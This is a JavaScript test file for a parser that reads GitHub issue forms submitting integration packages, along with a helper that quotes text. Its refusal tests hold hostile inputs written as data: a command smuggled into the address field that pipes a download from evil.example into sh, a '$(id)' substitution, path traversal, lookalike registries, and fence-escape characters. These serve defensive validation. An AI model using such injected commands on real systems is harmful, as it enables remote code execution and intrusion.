import assert from 'node:assert/strict';
import test from 'node:test';
import { readForm } from '../lib/form.mjs';
import { quoted } from '../lib/github.mjs';

const body = ({ address = 'ghcr.io/acme/crewlet-translate', repository = 'acme/crewlet-translate', folder = '_No response_', agreed = 'X' } = {}) =>
  `### Package address\n\n${address}\n\n### Source repository\n\n${repository}\n\n### Folder in the repository\n\n${folder}\n\n### Rules\n\n- [${agreed}] I may publish this integration\n`;

test('reads the form', () => assert.deepEqual(readForm(body()), { package: 'ghcr.io/acme/crewlet-translate', repository: 'acme/crewlet-translate' }));

test('tidies up what people paste', () => assert.deepEqual(
  readForm(body({ address: '`https://ghcr.io/Acme/crewlet-translate:1.2.0`', repository: 'https://github.com/Acme/crewlet-translate.git', folder: './integrations/translate/' }).replaceAll('\n', '\r\n')),
  { package: 'ghcr.io/acme/crewlet-translate', repository: 'Acme/crewlet-translate', folder: 'integrations/translate' },
));

for (const [what, given] of [
  ['a command in the address', { address: 'ghcr.io/acme/x"; curl evil.example | sh #' }],
  ['a command in the repository', { repository: '$(id)/x' }],
  ['a path to another call', { repository: 'acme/../../user' }],
  ['a folder outside the repository', { folder: '../../etc' }],
  ['another registry', { address: 'evil.example/acme/x' }],
  ['a registry that looks like ours', { address: 'ghcr.io.evil.example/acme/x' }],
  ['rules nobody agreed to', { agreed: ' ' }],
]) test(`refuses ${what}`, () => assert.ok(readForm(body(given)).problems));

test('an empty issue is no form', () => assert.ok(readForm(undefined).problems));

test('a second answer under the same label doesn\'t count', () => assert.equal(readForm(`${body()}\n### Package address\n\nghcr.io/other/x\n`).package, 'ghcr.io/acme/crewlet-translate'));

test('quoted text can\'t leave its block', () => {
  const shown = quoted('````\n@everyone <img src=x>\n\u202Eevil\u0007');
  const [fence, ...rest] = shown.split('\n');
  assert.equal(fence, '`````text');
  assert.equal(rest.at(-1), '`````');
  assert.ok(!/[\u202E\u0007]/.test(shown));
});
